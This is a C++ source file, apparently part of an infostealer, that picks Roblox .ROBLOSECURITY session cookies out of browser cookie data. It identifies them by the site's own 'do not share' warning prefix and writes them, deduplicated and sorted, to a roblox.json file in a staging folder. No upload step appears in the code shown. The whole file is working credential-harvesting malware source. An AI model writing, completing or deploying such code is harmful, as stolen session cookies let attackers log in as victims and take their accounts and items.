#include "collector.hpp"

// ---------- Roblox ----------

static const char* ROBLOX_WARNING =
    "_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_";

static bool is_hex_digit(unsigned char c) {
    return (c >= '0' && c <= '9') || (c >= 'A' && c <= 'F') || (c >= 'a' && c <= 'f');
}

bool is_roblox_cookie(const std::string& name, const std::string& value) {
    if (lower(name) == ".roblosecurity") return !value.empty();
    if (value.rfind(ROBLOX_WARNING, 0) != 0) return false;
    std::string tail = value.substr(std::strlen(ROBLOX_WARNING));
    if (tail.rfind("GgIQAQ.", 0) == 0) tail.erase(0, 7);
    if (tail.empty()) return false;
    for (unsigned char c : tail) if (!is_hex_digit(c)) return false;
    return true;
}

void add_roblox_cookies(const std::string& label, const std::vector<std::vector<std::string>>& cookie_rows) {
    static std::unordered_set<std::string> seen;
    for (const auto& row : cookie_rows) {
        if (row.size() < 5) continue;
        if (!is_roblox_cookie(row[1], row[4])) continue;
        if (seen.count(row[4])) continue;
        seen.insert(row[4]);
        ROBLOX_COOKIE_ROWS.push_back({label, row[0], row[1], row[2], row[3], row[4]});
    }
}

void write_roblox_cookies(const fs::path& stage) {
    static const std::vector<std::string> headers =
        {"source", "host", "name", "path", "expires", "cookie"};
    std::vector<std::vector<std::string>> rows;
    rows.reserve(ROBLOX_COOKIE_ROWS.size());
    for (const auto& row : ROBLOX_COOKIE_ROWS) {
        if (row.size() < 6) continue;
        rows.push_back({row[0], row[1], row[2], row[3], row[4], row[5]});
    }
    std::stable_sort(rows.begin(), rows.end(), [&](const auto& a, const auto& b) {
        for (size_t i = 1; i < headers.size(); ++i) {
            int cmp = natural_cmp(a[i], b[i]);
            if (cmp != 0) return cmp < 0;
        }
        return false;
    });
    auto field = [](const char* key, const std::string& value, size_t indent) {
        return std::string(indent, ' ') + json_string(key) + ": " +
               json_string(safe_text(value.empty() ? "-" : value));
    };
    std::string payload = "{\r\n  \"count\": " + std::to_string(rows.size()) +
                          ",\r\n  \"cookies\": [";
    if (!rows.empty()) {
        payload += "\r\n";
        for (size_t i = 0; i < rows.size(); ++i) {
            payload += "    {\r\n";
            for (size_t h = 0; h < headers.size(); ++h) {
                payload += field(headers[h].c_str(), rows[i][h], 6);
                if (h + 1 < headers.size()) payload += ",";
                payload += "\r\n";
            }
            payload += "    }";
            if (i + 1 < rows.size()) payload += ",";
            payload += "\r\n";
        }
    }
    payload += "  ]\r\n}\r\n";
    write_json_file(stage / "roblox.json", payload);
    logmsg("roblox cookies: " + std::to_string(ROBLOX_COOKIE_ROWS.size()));
}
